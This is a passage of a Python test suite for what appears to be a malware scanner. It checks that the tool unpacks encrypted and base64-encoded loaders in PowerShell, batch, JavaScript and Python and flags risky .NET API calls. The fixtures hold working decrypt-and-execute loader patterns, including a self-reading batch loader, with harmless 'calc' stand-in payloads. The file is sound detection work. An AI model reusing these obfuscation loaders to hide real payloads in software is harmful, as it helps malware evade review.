        for source in ("$s=ConvertTo-SecureString '%s' -Key (1..16);iex ([Runtime.InteropServices.Marshal]::PtrToStringAuto("
                       "[Runtime.InteropServices.Marshal]::SecureStringToBSTR($s)))",
                       "iex (New-Object Management.Automation.PSCredential('a',('%s'|ConvertTo-SecureString -Key (1..16)))).GetNetworkCredential().Password"):
            self.assertIn('Write-Output "from a secure string"', psrun.undo(source % Ciphers.SECURE)[0])

    def test_wrong_key(self):
        data = samples.text64(samples.locked(self.COMMAND))
        for key in ("$k=[byte[]](1..32);", "$k=[byte[]](1..5);", "$k=Get-Something;"):
            source = self.KEYS + key + (f"$a=[Security.Cryptography.Aes]::Create();$x=[Convert]::FromBase64String('{data}');"
                                        "iex ([Text.Encoding]::UTF8.GetString($a.CreateDecryptor($k,$v).TransformFinalBlock($x,0,$x.Length)));Start-Sleep 'after it'")
            result = scan.scan(source.encode(), "a.ps1")
            self.assertNotIn("made up", result.text)
            self.assertIn("after it", "\n".join(psrun.undo(source)[0]))

    def test_batch(self):
        for name in ("powershell.exe", "%~nx0.exe"):
            result = self.found("a.bat", samples.loader_batch(self.PROGRAM, name), "a made-up text in it", "has a program hidden inside")
            self.assertEqual([hidden.data for hidden in result.protectors], [self.PROGRAM])
        self.assertEqual(scan.scan(samples.loader_batch(b"only text").encode(), "a.bat").protectors, [])

    def test_batch_reads_itself(self):
        text = samples.text64(self.COMMAND)
        for source in (f"@echo off\r\npowershell -nop -c \"$l=(gc '%~f0')[-1];iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($l.Substring(4))))\"\r\nrem {text}\r\n",
                       f"set \"zz={text[:20]}\"\r\nset \"yy={text[20:]}\"\r\npowershell -c \"iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($env:zz+$env:yy)))\"\r\n"):
            self.assertIn("Start-Process calc", "\n".join(tricks.undo(source, "bat")))

    def test_statements_without_a_sign_between(self):
        for source in ("function a($p){$p}$q=a 'go calc';iex $q", "foreach($l in 1){$x='go calc'}iex $x", "if(1){$x='go calc'}iex $x"):
            self.assertIn("go calc", psrun.undo(source)[0], source)

    def test_javascript(self):
        script = b"require('child_process').exec('calc made-up')"
        salt = b"saltsalt"
        key = ciphers.key_from_password(b"made up", salt, 48)
        text = samples.text64(b"Salted__" + salt + samples.locked(script, key[:32], key[32:]))
        k, v, data = samples.KEY.hex(), samples.IV.hex(), samples.locked(script)
        for source in (
                f"const c=require('crypto');const d=c.createDecipheriv('aes-256-cbc',Buffer.from('{k}','hex'),Buffer.from('{v}','hex'));"
                f"let o=d.update('{data.hex()}','hex','utf8');o+=d.final('utf8');eval(o)",
                f"import {{createDecipheriv,createHash}} from 'crypto';const k=createHash('sha256').update('made up').digest();"
                f"const d=createDecipheriv('aes-256-cbc',k,Buffer.from('{v}','hex'));new Function(Buffer.concat([d.update("
                f"Buffer.from('{samples.text64(samples.locked(script, hashlib.sha256(b'made up').digest()))}','base64')),d.final()]).toString())()",
                f"const C=require('crypto-js');eval(C.AES.decrypt('{text}','made up').toString(C.enc.Utf8))",
                f"var k=CryptoJS.enc.Hex.parse('{k}');eval(CryptoJS.AES.decrypt({{ciphertext:CryptoJS.enc.Base64.parse('{samples.text64(data)}')}},k,"
                f"{{iv:CryptoJS.enc.Hex.parse('{v}'),mode:CryptoJS.mode.CBC,padding:CryptoJS.pad.Pkcs7}}).toString(CryptoJS.enc.Utf8))"):
            with self.subTest(source=source[:60]):
                self.found("a.js", source, "exec('calc made-up')")

    def test_harmless(self):
        source = self.KEYS + ("$a=[Security.Cryptography.Aes]::Create();$a.Key=$k;$a.IV=$v;"
                              f"$x=[Convert]::FromBase64String('{samples.text64(samples.locked(b'the title of a window'))}');"
                              "$t=[Text.Encoding]::UTF8.GetString($a.CreateDecryptor().TransformFinalBlock($x,0,$x.Length))")
        self.assertNotIn((scan.HIGH, "hides commands with encryption"), scan.scan(source.encode(), "a.ps1").hits)

    def test_python(self):
        key, token = samples.fernet(b"import os\nos.system('calc made-up')\n" + b"#" * 40)
        source = f"from cryptography.fernet import Fernet\nexec(Fernet(b'{key}').decrypt(b'{token}'))\n"
        self.found("a.py", source, "os.system('calc made-up')", "hides its own code in packed data")
        self.assertNotIn("calc", scan.scan(source.replace(key[:4], "AAAA").encode(), "a.py").text)


class DotNet(unittest.TestCase):
    CALLS = [("System.Net", "WebClient", "DownloadString"), ("System.Diagnostics", "Process", "Start"), ("System.Drawing", "Graphics", "CopyFromScreen")]

    def test_reading(self):
        image = pe.PE(samples.dotnet(self.CALLS, ["one", "caf\u00e9 \u20ac", "x" * 200], [("GetAsyncKeyState", "user32.dll")], [("a.txt", b"hello")]))
        net = image.dotnet()
        self.assertEqual(net.calls, ["System.Net.WebClient::DownloadString", "System.Diagnostics.Process::Start", "System.Drawing.Graphics::CopyFromScreen"])
        self.assertEqual(net.texts, ["one", "caf\u00e9 \u20ac", "x" * 200])
        self.assertEqual(net.native, [("GetAsyncKeyState", "user32.dll")])
        self.assertEqual(list(net.files()), [("a.txt", b"hello")])
        self.assertEqual({label for label, _ in image.abilities()}, {"goes online", "starts programs", "records the screen", "keyboard, screen or clipboard"})
        self.assertIsNone(pe.PE(samples.dll({"KERNEL32.dll": ["Sleep"]})).dotnet())

    def test_files_inside(self):
        inner = samples.dotnet(texts=["the inner one"])
        packer = zlib.compressobj(wbits=-15)
        packed = packer.compress(inner) + packer.flush()
        program = samples.dotnet(files=[("a.dat", inner), ("b.compressed", packed), ("costura.lib.dll.compressed", packed), ("c.resources", b"\xce\xca\xef\xbe....." + inner)])
        with tempfile.TemporaryDirectory() as folder:
            path = os.path.join(folder, "a.exe")
            with open(path, "wb") as handle:
                handle.write(program)
            entries = {entry.name.split(" >> ")[-1]: entry.data for entry in files.walk(path)}
        self.assertEqual({name for name, data in entries.items() if data == inner}, {"a.dat", "b.compressed", "c.resources at 9"})
        self.assertIn("costura.lib.dll.compressed", "\n".join(report.describe("a.exe", program)[2]))

    def test_scrambled_names(self):
        for own, scrambled in ((["Main", "LoadSettings"] * 20, False), ([chr(0x4E00 + i) for i in range(30)], True), ([f"a{i}" for i in range(30)], True)):
            self.assertEqual(pe.PE(samples.dotnet(own=own)).dotnet().scrambled(), scrambled)
        self.assertIn("scrambled", "\n".join(report.describe("a.exe", samples.dotnet(own=["a"] * 30))[2]))

    def test_texts_stay_apart(self):
        found = scan.scan_program(samples.dotnet(texts=["https://example.com/a.txt", "3only"]))
        self.assertEqual(found.urls, ["https://example.com/a.txt"])

    def test_damaged(self):
        good = samples.dotnet(self.CALLS, ["one"], [("GetAsyncKeyState", "user32.dll")], [("a.txt", b"hello")])
        chance = random.Random(4)
        for _ in range(1500):
            data = bytearray(good)
            for _ in range(chance.choice((1, 3, 20))):
                data[chance.randrange(0x200, len(data))] = chance.choice((0, 1, 127, 255, chance.randrange(256)))
            net = pe.PE(bytes(data)).dotnet()
            list(net.files() if net else ())
        self.assertIn("damaged", "\n".join(report.describe("a.exe", good.replace(b"BSJB", b"BSJX"))[2]))


if __name__ == "__main__":
    unittest.main()
